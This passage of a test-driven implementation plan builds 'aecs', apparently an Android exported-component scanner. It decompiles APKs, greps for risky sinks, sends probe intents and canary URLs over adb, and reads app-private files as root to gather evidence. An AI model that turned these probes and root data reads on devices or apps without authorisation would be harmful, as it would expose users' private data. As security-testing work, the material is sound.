BOUND = """package com.t;
public class Bound extends Service {
    private final IFoo.Stub binder = new IFoo.Stub() { };
    public IBinder onBind(Intent intent) { return this.binder; }
}
"""


def _index(tmp_path):
    root = tmp_path / "sources" / "com" / "t"
    root.mkdir(parents=True)
    for name, src in {"Web": WEB, "Prov": PROV, "Other": OTHER, "Svc": SVC, "Bound": BOUND}.items():
        (root / f"{name}.java").write_text(src)
    return CodeIndex(tmp_path / "sources")


def test_has_class_handles_inner_and_missing(tmp_path):
    idx = _index(tmp_path)
    assert idx.has_class("com.t.Web")
    assert idx.has_class("com.t.Web$1")
    assert not idx.has_class("com.t.Missing")
    assert not CodeIndex(None).has_class("com.t.Web")


def test_extras_and_sinks(tmp_path):
    idx = _index(tmp_path)
    assert idx.extras("com.t.Web") == {"url": "String", "debug": "Boolean", "next": "Parcelable"}
    assert {"webview_load", "intent_from_extra", "starts_intent"} <= idx.sinks("com.t.Web")
    prov = idx.sinks("com.t.Prov")
    assert {"raw_query", "query_builder", "open_file", "uri_path", "new_file"} <= prov
    assert "strict_builder" not in prov


def test_service_sinks_and_stubs(tmp_path):
    idx = _index(tmp_path)
    assert {"on_start_command", "on_bind", "on_bind_null"} <= idx.sinks("com.t.Svc")
    bound = idx.sinks("com.t.Bound")
    assert "on_bind" in bound and "on_bind_null" not in bound
    assert idx.stub_names("com.t.Bound") == ["IFoo"]


def test_provider_paths(tmp_path):
    idx = _index(tmp_path)
    assert idx.provider_paths("com.t.Prov", ["com.t.a"]) == ["files/x", "items/1", "other/aecs", "users"]
    assert CodeIndex(None).provider_paths("com.t.Prov", ["com.t.a"]) == []
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_code.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.static.code'`.

- [ ] **Step 3: Implement**

`aecs/static/code.py`:
```python
from __future__ import annotations

import re
from pathlib import Path

EXTRA_RE = re.compile(
    r'\bget(String|Int|Boolean|Long|Float|Double|Parcelable|Serializable|Bundle'
    r'|StringArray|StringArrayList)Extra\(\s*"([^"]+)"')
ADDURI_RE = re.compile(r'\.addURI\(\s*([^,]+?)\s*,\s*"([^"]*)"')
CONTENT_URI_RE = re.compile(r'"content://([^/"]+)/([^"]*)"')
STUB_RE = re.compile(r'\b(\w+)\.Stub\b')
SINKS: dict[str, re.Pattern] = {
    "webview_load": re.compile(r'\.(loadUrl|loadData|loadDataWithBaseURL)\('),
    "raw_query": re.compile(r'\.(rawQuery|execSQL)\('),
    "query_builder": re.compile(r'\bSQLiteQueryBuilder\b'),
    "strict_builder": re.compile(r'\.setStrict\(\s*true\s*\)'),
    "open_file": re.compile(r'\bParcelFileDescriptor\s+open(Asset)?File\('),
    "uri_path": re.compile(r'\.(getLastPathSegment|getPath|getPathSegments)\(\)'),
    "new_file": re.compile(r'\bnew File\('),
    "intent_from_extra": re.compile(
        r'\(Intent\)\s*[\w.()]*getParcelableExtra\(|getParcelableExtra\([^)]*Intent\.class'),
    "starts_intent": re.compile(
        r'\b(startActivity|startActivityForResult|sendBroadcast|setResult|startService)\('),
    "get_data": re.compile(r'\bgetData\(\)|\bgetDataString\(\)'),
    "on_start_command": re.compile(r'\bonStartCommand\(|\bonHandleIntent\('),
    "on_bind": re.compile(r'\bIBinder\s+onBind\('),
    "on_bind_null": re.compile(r'IBinder\s+onBind\([^)]*\)\s*\{\s*return\s+null;\s*\}'),
}


def _concrete(path: str) -> str:
    segments = path.strip("/").split("/")
    return "/".join("1" if s == "#" else "aecs" if s == "*" else s for s in segments)


class CodeIndex:
    def __init__(self, sources_dir: Path | None):
        self.root = sources_dir
        self._sources: dict[str, str | None] = {}
        self._all: list[tuple[Path, str]] | None = None

    def _file(self, cls: str) -> Path:
        outer = cls.split("$")[0]
        return self.root / (outer.replace(".", "/") + ".java")

    def has_class(self, cls: str) -> bool:
        return self.root is not None and self._file(cls).is_file()

    def source(self, cls: str) -> str | None:
        if cls not in self._sources:
            self._sources[cls] = (self._file(cls).read_text(errors="replace")
                                  if self.has_class(cls) else None)
        return self._sources[cls]

    def extras(self, cls: str) -> dict[str, str]:
        src = self.source(cls) or ""
        return {key: typ for typ, key in EXTRA_RE.findall(src)}

    def sinks(self, cls: str) -> set[str]:
        src = self.source(cls) or ""
        return {name for name, rx in SINKS.items() if rx.search(src)}

    def stub_names(self, cls: str) -> list[str]:
        return sorted(set(STUB_RE.findall(self.source(cls) or "")))

    def _all_sources(self) -> list[tuple[Path, str]]:
        if self._all is None:
            self._all = [] if self.root is None else [
                (p, p.read_text(errors="replace")) for p in sorted(self.root.rglob("*.java"))]
        return self._all

    def provider_paths(self, cls: str, authorities: list[str]) -> list[str]:
        if self.root is None:
            return []
        own = self._file(cls)
        found: set[str] = set()
        for path, text in self._all_sources():
            for auth_expr, uri_path in ADDURI_RE.findall(text):
                if auth_expr.startswith('"'):
                    if auth_expr.strip('"') in authorities:
                        found.add(uri_path)
                elif path == own:
                    found.add(uri_path)
            for auth, uri_path in CONTENT_URI_RE.findall(text):
                if auth in authorities:
                    found.add(uri_path)
        return sorted({_concrete(p) for p in found} - {""})
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_code.py -v`
Expected: 4 passed.

- [ ] **Step 5: Commit**

```bash
git add aecs/static/code.py tests/test_code.py
git commit -m "feat: grep-level code index over jadx output"
```

---

### Task 5: Tool lookup and cached decompilation

**Files:**
- Create: `aecs/tools.py`, `aecs/static/decompile.py`
- Test: `tests/test_tools.py`, `tests/test_decompile.py`

**Interfaces:**
- Consumes: `aecs.proc.run`, `Result`, `ToolMissing`, `ProcTimeout` (Task 1).
- Produces:
  - `aecs.tools`: `sdk_dirs() -> list[Path]`, `find_tool(name: str) -> str | None`, `require(name: str) -> str` (raises `ToolMissing`).
  - `aecs.static.decompile`: `DecompileError`; `Decompiled(sha256, apktool_dir, sources_dir: Path|None, manifest: Path, apktool_yml: Path)`; `pick_base_apk(path: Path) -> tuple[Path, list[Path]]`; `decompile(apk: Path, work: Path) -> Decompiled`.

- [ ] **Step 1: Write the failing tests**

`tests/test_tools.py`:
```python
import pytest

from aecs import tools
from aecs.proc import ToolMissing


def test_find_tool_uses_android_home(tmp_path, monkeypatch):
    adb = tmp_path / "platform-tools" / "adb"
    adb.parent.mkdir()
    adb.write_text("#!/bin/sh\n")
    adb.chmod(0o755)
    monkeypatch.setattr(tools.shutil, "which", lambda name: None)
    monkeypatch.setenv("ANDROID_HOME", str(tmp_path))
    assert tools.find_tool("adb") == str(adb)


def test_require_raises_when_missing(monkeypatch):
    monkeypatch.setattr(tools, "find_tool", lambda name: None)
    with pytest.raises(ToolMissing, match="aecs doctor"):
        tools.require("jadx")
```

`tests/test_decompile.py`:
```python
from pathlib import Path

import pytest

from aecs.proc import Result
from aecs.static import decompile as mod


def test_pick_base_apk_from_dir_and_file(tmp_path):
    (tmp_path / "base.apk").write_bytes(b"a")
    (tmp_path / "split_config.arm64_v8a.apk").write_bytes(b"bbbb")
    base, apks = mod.pick_base_apk(tmp_path)
    assert base.name == "base.apk" and len(apks) == 2
    single = tmp_path / "base.apk"
    assert mod.pick_base_apk(single) == (single, [single])


def _fake_tools(monkeypatch, create=True):
    calls = []

    def fake_run(cmd, timeout=120, cwd=None):
        calls.append(cmd[0])
        if "apktool" in cmd[0]:
            out = Path(cmd[cmd.index("-o") + 1])
            if create:
                out.mkdir(parents=True, exist_ok=True)
                (out / "AndroidManifest.xml").write_text("<manifest/>")
                (out / "apktool.yml").write_text("")
        else:
            (Path(cmd[cmd.index("-d") + 1]) / "sources").mkdir(parents=True, exist_ok=True)
        return Result(cmd, 0, "", "boom" if not create else "")

    monkeypatch.setattr(mod, "run", fake_run)
    monkeypatch.setattr(mod, "require", lambda name: f"/bin/{name}")
    return calls


def test_decompile_runs_tools_once_and_caches(tmp_path, monkeypatch):
    calls = _fake_tools(monkeypatch)
    apk = tmp_path / "a.apk"
    apk.write_bytes(b"x")
    d1 = mod.decompile(apk, tmp_path / "work")
    d2 = mod.decompile(apk, tmp_path / "work")
    assert calls == ["/bin/apktool", "/bin/jadx"]
    assert d1.manifest.exists() and d1.sources_dir.is_dir()
    assert d1.sha256 == d2.sha256


def test_decompile_reports_apktool_failure(tmp_path, monkeypatch):
    _fake_tools(monkeypatch, create=False)
    apk = tmp_path / "a.apk"
    apk.write_bytes(b"x")
    with pytest.raises(mod.DecompileError, match="boom"):
        mod.decompile(apk, tmp_path / "work")
```

- [ ] **Step 2: Run tests to verify they fail**

Run: `uv run pytest tests/test_tools.py tests/test_decompile.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.tools'`.

- [ ] **Step 3: Implement**

`aecs/tools.py`:
```python
from __future__ import annotations

import os
import shutil
from pathlib import Path

from aecs.proc import ToolMissing

SDK_SUBDIRS = {"adb": "platform-tools", "emulator": "emulator"}


def sdk_dirs() -> list[Path]:
    dirs = [os.environ.get("ANDROID_HOME"), os.environ.get("ANDROID_SDK_ROOT")]
    candidates = [Path(d) for d in dirs if d]
    candidates += [Path.home() / "Library/Android/sdk", Path.home() / "Android/Sdk",
                   Path("/opt/homebrew/share/android-commandlinetools")]
    return candidates


def find_tool(name: str) -> str | None:
    found = shutil.which(name)
    if found:
        return found
    sub = SDK_SUBDIRS.get(name)
    if sub:
        for d in sdk_dirs():
            cand = d / sub / name
            if cand.is_file() and os.access(cand, os.X_OK):
                return str(cand)
    return None


def require(name: str) -> str:
    path = find_tool(name)
    if path is None:
        raise ToolMissing(f"{name} not found; run `aecs doctor` for install steps")
    return path
```

`aecs/static/decompile.py`:
```python
from __future__ import annotations

import hashlib
from dataclasses import dataclass
from pathlib import Path

from aecs.proc import ProcTimeout, run
from aecs.tools import require


class DecompileError(RuntimeError):
    pass


@dataclass
class Decompiled:
    sha256: str
    apktool_dir: Path
    sources_dir: Path | None
    manifest: Path
    apktool_yml: Path


def sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def pick_base_apk(path: Path) -> tuple[Path, list[Path]]:
    """Return (APK to decompile, all APKs to install)."""
    if path.is_dir():
        apks = sorted(path.glob("*.apk"))
        if not apks:
            raise ValueError(f"no .apk files in {path}")
        base = next((a for a in apks if a.name == "base.apk"),
                    max(apks, key=lambda a: a.stat().st_size))
        return base, apks
    return path, [path]


def decompile(apk: Path, work: Path) -> Decompiled:
    digest = sha256_file(apk)
    out = work / digest[:16]
    apktool_dir, jadx_dir = out / "apktool", out / "jadx"
    if not (apktool_dir / ".done").exists():
        r = run([require("apktool"), "d", "-f", "-s", "-o", str(apktool_dir), str(apk)], timeout=600)
        if not (apktool_dir / "AndroidManifest.xml").exists():
            raise DecompileError(f"apktool failed: {(r.err or r.out)[-2000:]}")
        (apktool_dir / ".done").touch()
    if not (jadx_dir / ".done").exists():
        try:
            # jadx exits non-zero when some classes fail; partial output is still usable.
            run([require("jadx"), "--no-res", "--show-bad-code", "-d", str(jadx_dir), str(apk)],
                timeout=1800)
            jadx_dir.mkdir(parents=True, exist_ok=True)
            (jadx_dir / ".done").touch()
        except ProcTimeout:
            pass  # keep whatever was written; missing classes become "code unavailable"
    sources = jadx_dir / "sources"
    return Decompiled(digest, apktool_dir, sources if sources.is_dir() else None,
                      apktool_dir / "AndroidManifest.xml", apktool_dir / "apktool.yml")
```

- [ ] **Step 4: Run tests to verify they pass**

Run: `uv run pytest tests/test_tools.py tests/test_decompile.py -v`
Expected: 5 passed.

- [ ] **Step 5: Commit**

```bash
git add aecs/tools.py aecs/static/decompile.py tests/test_tools.py tests/test_decompile.py
git commit -m "feat: tool lookup and cached apktool/jadx decompilation"
```

---

### Task 6: Executor, evidence collector, test fakes

**Files:**
- Create: `aecs/device/__init__.py` (empty), `aecs/device/executor.py`, `aecs/device/evidence.py`, `tests/fakes.py`
- Test: `tests/test_executor.py`, `tests/test_evidence.py`

**Interfaces:**
- Consumes: `aecs.proc.run`, `Result` (Task 1); `Component`, `ComponentType` (Task 1); `CodeIndex` (Task 4).
- Produces:
  - `aecs.device.executor`: `Executor` Protocol with `shell(args, timeout=60) -> Result`, `root_shell(args, timeout=60) -> Result`, `deliver(args, timeout=60) -> Result`, `adb(args, timeout=120) -> Result`, `replay(args) -> str`; `AdbExecutor(adb_path: str, serial: str, min_interval: float = 1.0, sleep=time.sleep, clock=time.monotonic)`.
  - `aecs.device.evidence`: `EvidenceCollector(ex: Executor, package: str, sleep=time.sleep)` with `clear_logcat()`, `logcat() -> str`, `resumed_activity() -> str|None`, `screenshot(dest: Path) -> bool`, `ui_dump() -> str`, `data_snapshot() -> dict[str,str]` (relative path → md5), `noisy_files(wait: float = 3.0) -> set[str]`, `read_data_file(rel: str) -> str`, `crash(log: str) -> str|None`; free functions `diff_snapshots(before, after, ignore=frozenset()) -> dict[str,str]`, `normalize_component(flat: str) -> str`, `is_denied(text: str) -> bool`.
  - `tests/fakes.py`: `FakeExecutor(rules: dict[str, str|list[str]] | None)` with `.on(needle, *outputs)`, `.calls`, `.delivered()`; rules match substrings of `"<kind>: <shlex-joined args>"` where kind is `shell`/`root`/`deliver`/`adb`; `comp(name="com.t.A", type=ComponentType.ACTIVITY, **kw) -> Component`; `code_with(tmp_path, classes: dict[str,str]) -> CodeIndex`.

- [ ] **Step 1: Write test fakes**

Create empty `aecs/device/__init__.py`.

`tests/fakes.py`:
```python
from __future__ import annotations

import shlex
from pathlib import Path

from aecs.proc import Result
from aecs.report.models import Component, ComponentType
from aecs.static.code import CodeIndex


class FakeExecutor:
    """Executor double.

    Rules map a substring of '<kind>: <shlex-joined args>' to output. kind is one of
    shell, root, deliver, adb. A list output is consumed one item per call and its
    last item repeats. Unmatched commands return empty output.
    """

    def __init__(self, rules: dict[str, str | list[str]] | None = None):
        self.rules: list[tuple[str, list[str]]] = [
            (k, list(v) if isinstance(v, list) else [v]) for k, v in (rules or {}).items()]
        self.calls: list[str] = []

    def on(self, needle: str, *outputs: str) -> FakeExecutor:
        self.rules.insert(0, (needle, list(outputs)))
        return self

    def _answer(self, kind: str, args: list[str]) -> Result:
        line = f"{kind}: {shlex.join(args)}"
        self.calls.append(line)
        for needle, outs in self.rules:
            if needle in line:
                out = outs.pop(0) if len(outs) > 1 else outs[0]
                return Result([kind, *args], 0, out, "")
        return Result([kind, *args], 0, "", "")

    def shell(self, args, timeout=60):
        return self._answer("shell", args)

    def root_shell(self, args, timeout=60):
        return self._answer("root", args)

    def deliver(self, args, timeout=60):
        return self._answer("deliver", args)

    def adb(self, args, timeout=120):
        return self._answer("adb", args)

    def replay(self, args) -> str:
        return "adb shell " + shlex.quote(shlex.join(args))

    def delivered(self) -> list[str]:
        return [c.removeprefix("deliver: ") for c in self.calls if c.startswith("deliver: ")]


def comp(name: str = "com.t.A", type: ComponentType = ComponentType.ACTIVITY, **kw) -> Component:
    kw.setdefault("cls", name)
    return Component(type=type, name=name, package="com.t", exported=True, **kw)


def code_with(tmp_path: Path, classes: dict[str, str]) -> CodeIndex:
    root = tmp_path / "sources"
    root.mkdir(exist_ok=True)
    for cls, src in classes.items():
        f = root / (cls.replace(".", "/") + ".java")
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(src)
    return CodeIndex(root)
```

- [ ] **Step 2: Write the failing tests**

`tests/test_executor.py`:
```python
import shlex

from aecs.device import executor as mod
from aecs.proc import Result


def _capture(monkeypatch):
    seen = []
    monkeypatch.setattr(mod, "run", lambda cmd, timeout=120: seen.append(cmd) or Result(cmd, 0, "", ""))
    return seen


def test_shell_sends_one_quoted_device_command(monkeypatch):
    seen = _capture(monkeypatch)
    mod.AdbExecutor("/sdk/adb", "emulator-5554").shell(["am", "start", "--es", "msg", "a b"])
    assert seen[-1] == ["/sdk/adb", "-s", "emulator-5554", "shell", "am start --es msg 'a b'"]


def test_root_shell_wraps_in_su(monkeypatch):
    seen = _capture(monkeypatch)
    mod.AdbExecutor("adb", "s").root_shell(["cat", "/data/data/p/x"])
    assert seen[-1][-1] == "su 0 sh -c 'cat /data/data/p/x'"


def test_deliver_is_paced(monkeypatch):
    _capture(monkeypatch)
    now, slept = [0.0], []

    def sleep(s):
        slept.append(s)
        now[0] += s

    ex = mod.AdbExecutor("adb", "s", min_interval=1.0, sleep=sleep, clock=lambda: now[0])
    ex.deliver(["true"])
    ex.deliver(["true"])
    assert slept == [1.0]


def test_replay_is_copy_pasteable():
    line = mod.AdbExecutor("adb", "s").replay(["am", "start", "--es", "k", "a b"])
    assert shlex.split(line) == ["adb", "shell", "am start --es k 'a b'"]
```

`tests/test_evidence.py`:
```python
from aecs.device.evidence import (
    EvidenceCollector, diff_snapshots, is_denied, normalize_component,
)
from tests.fakes import FakeExecutor

MD5_A = "d41d8cd98f00b204e9800998ecf8427e"
MD5_B = "0cc175b9c0f1b6a831c399e269772661"


def _ev(rules):
    return EvidenceCollector(FakeExecutor(rules), "com.t", sleep=lambda s: None)


def test_resumed_activity_old_and_new_formats():
    for out in ["  mResumedActivity: ActivityRecord{4c2 u0 com.t/.Hidden t12}",
                "    topResumedActivity=ActivityRecord{4c2 u0 com.t/.Hidden t12}"]:
        assert _ev({"dumpsys activity activities": out}).resumed_activity() == "com.t/com.t.Hidden"
    assert _ev({}).resumed_activity() is None


def test_data_snapshot_parses_md5sum_as_root():
    out = (f"{MD5_A}  /data/data/com.t/shared_prefs/a.xml\n"
           f"{MD5_B}  /data/data/com.t/files/x\n")
    fake = FakeExecutor({"root: find /data/data/com.t": out})
    snap = EvidenceCollector(fake, "com.t").data_snapshot()
    assert snap == {"shared_prefs/a.xml": MD5_A, "files/x": MD5_B}


def test_noisy_files_compares_two_snapshots():
    ev = _ev({"root: find": [f"{MD5_A}  /data/data/com.t/files/log", f"{MD5_B}  /data/data/com.t/files/log"]})
    assert ev.noisy_files() == {"files/log"}


def test_diff_snapshots_ignores_noisy():
    before = {"a": "1", "b": "1", "n": "1"}
    after = {"a": "2", "c": "1", "n": "2"}
    assert diff_snapshots(before, after, {"n"}) == {"a": "changed", "b": "removed", "c": "added"}


def test_crash_only_for_target_package():
    log = ("E AndroidRuntime: FATAL EXCEPTION: main\n"
           "E AndroidRuntime: Process: com.t, PID: 123\n"
           "E AndroidRuntime: java.lang.NullPointerException\n")
    ev = _ev({})
    assert "NullPointerException" in ev.crash(log)
    assert ev.crash(log.replace("com.t,", "com.other,")) is None


def test_helpers():
    assert normalize_component("com.t/.A") == "com.t/com.t.A"
    assert normalize_component("com.t/com.x.A") == "com.t/com.x.A"
    assert is_denied("java.lang.SecurityException: Permission Denial: starting Intent")
    assert is_denied("Error: Requires permission com.t.X")
    assert not is_denied("Status: ok")
```

- [ ] **Step 3: Run tests to verify they fail**

Run: `uv run pytest tests/test_executor.py tests/test_evidence.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.device.executor'`.

- [ ] **Step 4: Implement**

`aecs/device/executor.py`:
```python
from __future__ import annotations

import math
import shlex
import time
from typing import Protocol

from aecs.proc import Result, run


class Executor(Protocol):
    def shell(self, args: list[str], timeout: float = 60) -> Result: ...
    def root_shell(self, args: list[str], timeout: float = 60) -> Result: ...
    def deliver(self, args: list[str], timeout: float = 60) -> Result: ...
    def adb(self, args: list[str], timeout: float = 120) -> Result: ...
    def replay(self, args: list[str]) -> str: ...


class AdbExecutor:
    """adb-backed Executor.

    shell(): read-only commands as uid 2000. root_shell(): evidence reads through `su 0`.
    deliver(): payload commands as uid 2000, paced by min_interval seconds.
    """

    def __init__(self, adb_path: str, serial: str, min_interval: float = 1.0,
                 sleep=time.sleep, clock=time.monotonic):
        self.adb_path = adb_path
        self.serial = serial
        self.min_interval = min_interval
        self._sleep = sleep
        self._clock = clock
        self._last = -math.inf

    def adb(self, args: list[str], timeout: float = 120) -> Result:
        return run([self.adb_path, "-s", self.serial, *args], timeout=timeout)

    def shell(self, args: list[str], timeout: float = 60) -> Result:
        return self.adb(["shell", shlex.join(args)], timeout)

    def root_shell(self, args: list[str], timeout: float = 60) -> Result:
        return self.shell(["su", "0", "sh", "-c", shlex.join(args)], timeout)

    def deliver(self, args: list[str], timeout: float = 60) -> Result:
        wait = self._last + self.min_interval - self._clock()
        if wait > 0:
            self._sleep(wait)
        try:
            return self.shell(args, timeout)
        finally:
            self._last = self._clock()

    def replay(self, args: list[str]) -> str:
        return "adb shell " + shlex.quote(shlex.join(args))
```

`aecs/device/evidence.py`:
```python
from __future__ import annotations

import re
import time
from pathlib import Path

from aecs.device.executor import Executor

RESUMED_RE = re.compile(
    r'(?:mResumedActivity|topResumedActivity|ResumedActivity)[:=]\s*ActivityRecord\{\S+ u\d+ (\S+)')
DENIAL_MARKERS = ("Permission Denial", "SecurityException", "Requires permission",
                  "requires permission")
SHOT = "/sdcard/aecs_shot.png"
UI = "/sdcard/aecs_ui.xml"


def normalize_component(flat: str) -> str:
    pkg, _, cls = flat.partition("/")
    if cls.startswith("."):
        cls = pkg + cls
    return f"{pkg}/{cls}"


def is_denied(text: str) -> bool:
    return any(marker in text for marker in DENIAL_MARKERS)


def diff_snapshots(before: dict[str, str], after: dict[str, str],
                   ignore: set[str] | frozenset[str] = frozenset()) -> dict[str, str]:
    changes: dict[str, str] = {}
    for path in before.keys() | after.keys():
        if path in ignore:
            continue
        if path not in after:
            changes[path] = "removed"
        elif path not in before:
            changes[path] = "added"
        elif before[path] != after[path]:
            changes[path] = "changed"
    return dict(sorted(changes.items()))


class EvidenceCollector:
    def __init__(self, ex: Executor, package: str, sleep=time.sleep):
        self.ex = ex
        self.package = package
        self.data_dir = f"/data/data/{package}"
        self._sleep = sleep

    def clear_logcat(self) -> None:
        self.ex.adb(["logcat", "-c"])

    def logcat(self) -> str:
        return self.ex.adb(["logcat", "-d", "-v", "threadtime"]).out

    def resumed_activity(self) -> str | None:
        m = RESUMED_RE.search(self.ex.shell(["dumpsys", "activity", "activities"]).out)
        return normalize_component(m.group(1)) if m else None

    def screenshot(self, dest: Path) -> bool:
        self.ex.shell(["screencap", "-p", SHOT])
        r = self.ex.adb(["pull", SHOT, str(dest)])
        self.ex.shell(["rm", "-f", SHOT])
        return r.ok and dest.exists()

    def ui_dump(self) -> str:
        self.ex.shell(["uiautomator", "dump", UI])
        return self.ex.shell(["cat", UI]).out

    def data_snapshot(self) -> dict[str, str]:
        out = self.ex.root_shell([
            "find", self.data_dir, "-type", "f",
            "-not", "-path", "*/cache/*", "-not", "-path", "*/code_cache/*",
            "-exec", "md5sum", "{}", "+"]).out
        snap: dict[str, str] = {}
        prefix = self.data_dir + "/"
        for line in out.splitlines():
            parts = line.split(None, 1)
            if len(parts) == 2 and len(parts[0]) == 32:
                snap[parts[1].strip().removeprefix(prefix)] = parts[0]
        return snap

    def noisy_files(self, wait: float = 3.0) -> set[str]:
        first = self.data_snapshot()
        self._sleep(wait)
        return set(diff_snapshots(first, self.data_snapshot()))

    def read_data_file(self, rel: str) -> str:
        return self.ex.root_shell(["cat", f"{self.data_dir}/{rel}"]).out

    def crash(self, log: str) -> str | None:
        lines = log.splitlines()
        for i, line in enumerate(lines):
            if "FATAL EXCEPTION" in line and any(
                    f"Process: {self.package}," in nxt for nxt in lines[i + 1:i + 3]):
                return "\n".join(lines[i:i + 40])
        return None
```

- [ ] **Step 5: Run tests to verify they pass**

Run: `uv run pytest tests/test_executor.py tests/test_evidence.py -v`
Expected: 10 passed.

- [ ] **Step 6: Commit**

```bash
git add aecs/device tests/fakes.py tests/test_executor.py tests/test_evidence.py
git commit -m "feat: adb executor (uid 2000 delivery, su 0 evidence) and evidence collector"
```

---

### Task 7: Plugin base and activity plugin

**Files:**
- Create: `aecs/plugins/__init__.py` (empty), `aecs/plugins/base.py`, `aecs/plugins/activity.py`
- Modify: `tests/fakes.py` (append `make_ctx`)
- Test: `tests/test_activity.py`

**Interfaces:**
- Consumes: models (Task 1), `CodeIndex` (Task 4), `Executor`, `EvidenceCollector`, `is_denied` (Task 6).
- Produces:
  - `aecs.plugins.base`: `SHELL_UID = "shell (uid 2000)"`; `Plugin` Protocol (`component_type`, `detect(comp, code) -> list[Candidate]`, `exploit(cand, ctx) -> Finding`); `Options(allow_writes=False, canary_url=None)`; `ExploitContext(finding_id, executor, evidence, package, run_dir, options=Options(), noisy=set(), sleep=time.sleep)` with `evidence_dir`, `deliver(args) -> Result`, `save(name, content) -> str`, `screenshot(name="screen.png") -> str|None`, `wait(seconds)`, `finding(cand, status, notes=()) -> Finding`; `probe_id() -> str`; `extra_args(extras: dict[str,str], string_value: Callable[[str], str]) -> tuple[list[str], list[str]]`; `PROBE_NUMBERS`; `gate(comp, perm) -> tuple[Status|None, list[str]]`.
  - `aecs.plugins.activity`: `ActivityPlugin` (checks: `direct-launch`, `extra-input-reflected`, `webview-url-injection`, `intent-redirection`, `code-checks`); `canary_url(base: str|None, pid: str) -> str`.
  - `tests/fakes.py`: `make_ctx(fake, tmp_path, finding_id="001", package="com.t", noisy=None, **opts) -> ExploitContext`.

- [ ] **Step 1: Append `make_ctx` to `tests/fakes.py`**

Add at the end of `tests/fakes.py`:
```python
def make_ctx(fake, tmp_path: Path, finding_id: str = "001", package: str = "com.t",
             noisy: set[str] | None = None, **opts):
    from aecs.device.evidence import EvidenceCollector
    from aecs.plugins.base import ExploitContext, Options

    return ExploitContext(
        finding_id=finding_id, executor=fake,
        evidence=EvidenceCollector(fake, package, sleep=lambda s: None),
        package=package, run_dir=tmp_path, options=Options(**opts),
        noisy=noisy or set(), sleep=lambda s: None)
```

- [ ] **Step 2: Write the failing tests**

`tests/test_activity.py`:
```python
from aecs.plugins import activity as mod
from aecs.plugins.activity import ActivityPlugin
from aecs.plugins.base import SHELL_UID
from aecs.report.models import NO_PERM, Candidate, PermInfo, PermLevel, Status
from tests.fakes import FakeExecutor, code_with, comp, make_ctx

WEB = """package com.t;
public class A extends Activity {
    protected void onCreate(Bundle b) {
        String url = getIntent().getStringExtra("url");
        Intent next = (Intent) getIntent().getParcelableExtra("next");
        startActivity(next);
        this.webView.loadUrl(url);
    }
}
"""


def test_detect_without_code_flags_code_checks(tmp_path):
    cands = ActivityPlugin().detect(comp(is_launcher=True), code_with(tmp_path, {}))
    assert [c.check for c in cands] == ["code-checks"]
    assert cands[0].final_status is Status.CANDIDATE


def test_detect_from_code(tmp_path):
    cands = {c.check: c for c in ActivityPlugin().detect(comp(), code_with(tmp_path, {"com.t.A": WEB}))}
    assert set(cands) == {"direct-launch", "extra-input-reflected",
                          "webview-url-injection", "intent-redirection"}
    assert cands["intent-redirection"].final_status is Status.CANDIDATE
    assert cands["direct-launch"].final_status is None


def test_detect_privileged_marks_every_check(tmp_path):
    c = comp(perm=PermInfo("com.t.I", PermLevel.PRIVILEGED))
    cands = ActivityPlugin().detect(c, code_with(tmp_path, {"com.t.A": WEB}))
    assert {x.final_status for x in cands} == {Status.REQUIRES_PRIVILEGED}


def test_direct_launch_resumed_is_candidate_with_reachable_note(tmp_path):
    fake = FakeExecutor({
        "am start": "Status: ok\nActivity: com.t/.A",
        "dumpsys activity activities": "mResumedActivity: ActivityRecord{1 u0 com.t/.A t1}",
    })
    f = ActivityPlugin().exploit(Candidate(comp(), "direct-launch", NO_PERM), make_ctx(fake, tmp_path))
    assert f.status is Status.CANDIDATE
    assert any("reachable" in n for n in f.notes)
    assert f.replay == ["adb shell 'am start -W -n com.t/com.t.A'"]
    assert f.delivered_as == SHELL_UID


def test_direct_launch_denied_is_blocked(tmp_path):
    fake = FakeExecutor({"am start": "java.lang.SecurityException: Permission Denial: starting Intent"})
    f = ActivityPlugin().exploit(Candidate(comp(), "direct-launch", NO_PERM), make_ctx(fake, tmp_path))
    assert f.status is Status.BLOCKED


def test_extras_probe_in_logcat_confirms(tmp_path, monkeypatch):
    monkeypatch.setattr(mod, "probe_id", lambda: "abc")
    fake = FakeExecutor({"logcat -d": "I EchoActivity: msg=PROBE_abc_0"})
    cand = Candidate(comp(), "extra-input-reflected", NO_PERM,
                     params={"extras": {"msg": "String", "n": "Parcelable"}})
    f = ActivityPlugin().exploit(cand, make_ctx(fake, tmp_path))
    assert f.status is Status.CONFIRMED
    assert any("'msg' reflected in logcat" in n for n in f.notes)
    assert any("cannot set via am: n (Parcelable)" in n for n in f.notes)
    assert "--es msg PROBE_abc_0" in fake.delivered()[0]


def test_webview_canary_not_seen_points_to_host_log(tmp_path, monkeypatch):
    monkeypatch.setattr(mod, "probe_id", lambda: "abc")
    fake = FakeExecutor()
    cand = Candidate(comp(), "webview-url-injection", NO_PERM, params={"extras": {"url": "String"}})
    f = ActivityPlugin().exploit(cand, make_ctx(fake, tmp_path, canary_url="https://canary.example/x"))
    assert f.status is Status.CANDIDATE
    assert any("https://canary.example/x?aecs=abc" in n for n in f.notes)
    sent = fake.delivered()[0]
    assert "-d 'https://canary.example/x?aecs=abc'" in sent and "--es url" in sent


def test_webview_canary_in_logcat_confirms(tmp_path, monkeypatch):
    monkeypatch.setattr(mod, "probe_id", lambda: "abc")
    fake = FakeExecutor({"logcat -d": "I WebActivity: loading https://example.com/aecs-abc"})
    cand = Candidate(comp(), "webview-url-injection", NO_PERM, params={"extras": {"url": "String"}})
    f = ActivityPlugin().exploit(cand, make_ctx(fake, tmp_path))
    assert f.status is Status.CONFIRMED
```

- [ ] **Step 3: Run tests to verify they fail**

Run: `uv run pytest tests/test_activity.py -v`
Expected: FAIL with `ModuleNotFoundError: No module named 'aecs.plugins'`.

- [ ] **Step 4: Implement**

Create empty `aecs/plugins/__init__.py`.

`aecs/plugins/base.py`:
```python
from __future__ import annotations

import time
import uuid
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable, Protocol

from aecs.device.evidence import EvidenceCollector
from aecs.device.executor import Executor
